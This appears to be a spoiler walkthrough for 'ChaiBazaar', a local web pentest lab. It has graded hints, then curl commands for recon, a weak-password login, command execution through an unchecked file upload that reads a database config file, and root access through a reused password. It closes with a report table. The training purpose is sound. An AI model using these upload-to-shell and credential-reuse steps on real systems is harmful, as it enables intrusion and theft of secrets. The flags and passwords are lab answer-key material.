# ChaiBazaar — walkthrough (SPOILERS)

Try the lab on your own first. Below are **graded hints** (read one at a time),
then the full solution. Commands assume the app is on `http://127.0.0.1:8080`.

---

## Hints (open only what you need)

<details><summary>Hint 1 — where do I even start?</summary>

A pentest starts with *looking*, not attacking. Browse every page like a normal
visitor. Then do two things a visitor usually skips: **view the page source**
(the HTML), and open **/robots.txt**.
</details>

<details><summary>Hint 2 — I found a hidden login. What username?</summary>

You never need to guess the username — the site hands it to you. Look at the
**Our Team** page and the **email pattern** it spells out.
</details>

<details><summary>Hint 3 — the password</summary>

It's one of the most common weak passwords in the world: a word tied to the
company + `@` + `123`. Think about what this company sells.
</details>

<details><summary>Hint 4 — I'm in the admin panel. Now what?</summary>

The "upload a photo" form doesn't check the file type. The app runs uploaded
`.chai` "theme plugins" as shell commands. That's your command execution.
</details>

<details><summary>Hint 5 — foothold → root</summary>

You're a low-privilege user. Look for secrets lying on disk (a config file with
a database password). Then ask: *where else might that same password work?*
</details>

---

## Full solution

### Stage 1–2 — Recon & enumeration

```bash
curl -s http://127.0.0.1:8080/ | grep -i old-admin      # dev left a comment
curl -s http://127.0.0.1:8080/robots.txt                # Disallow: /old-admin
curl -s http://127.0.0.1:8080/team                       # "Rahul Sharma", firstname.lastname
curl -s http://127.0.0.1:8080/careers                    # OSINT: tech stack = WordPress
```

- Hidden page: **`/old-admin`**
- Email pattern `firstname.lastname` → username **`rahul.sharma`**

### Stage 3–4 — Weak login + file-upload → RCE

```bash
# log in (weak password)
curl -s -c jar.txt -d "username=rahul.sharma&password=Chai@123" \
     http://127.0.0.1:8080/old-admin

# write a "theme plugin" that is really a shell command, and upload it
printf 'id; echo ---; cat /opt/chaibazaar/app/data/config/db.conf' > shell.chai
curl -s -b jar.txt -F "photo=@shell.chai" http://127.0.0.1:8080/admin/upload
```

The response contains the command output → **command execution as the app user
(`chaiapp`)**. The user flag is in that user's home:

```bash
printf 'cat /home/chaiapp/user_flag.txt' > f.chai
curl -s -b jar.txt -F "photo=@f.chai" http://127.0.0.1:8080/admin/upload
# EXPLOIITLAB{w3b_f00th0ld_via_file_upload}
```

### Stage 5 — Pillaging

The config file you just read holds a database password **in plaintext**:

```
DB_PASSWORD=Ch@iBazaar_DB_2026
```

### Stage 6 — Privilege escalation via password reuse

The team reused that database password as the **root** password. From your
foothold, escalate (Docker version):

```bash
printf 'su root' > p.chai      # or: use an interactive shell inside the container
# in a real shell:  su root   ->  enter  Ch@iBazaar_DB_2026
cat /root/root_flag.txt
# EXPLOIITLAB{r00t_via_password_reuse}
```

> In the Docker lab, exec into the container and run it interactively:
> `docker exec -it chaibazaar bash`, then from `chaiapp` run `su root`.

---

## Report-style summary (practise writing this)

| # | Finding | Severity | Evidence |
|---|---------|----------|----------|
| 1 | Forgotten admin page `/old-admin` exposed | Medium | reachable without auth |
| 2 | Username enumeration via `/team` | Low | email pattern = login name |
| 3 | Weak/guessable password (`Chai@123`) | High | single-guess login |
| 4 | Unrestricted file upload → RCE | Critical | `.chai` runs as a command |
| 5 | Secrets in plaintext (`db.conf`) | High | DB password on disk |
| 6 | Password reuse (DB = root) | Critical | `su root` with DB password |

Always include: what you uploaded, which accounts/passwords you used, and when
you cleaned up — so the client can match it to their alerts and know it was you,
not a real attacker.
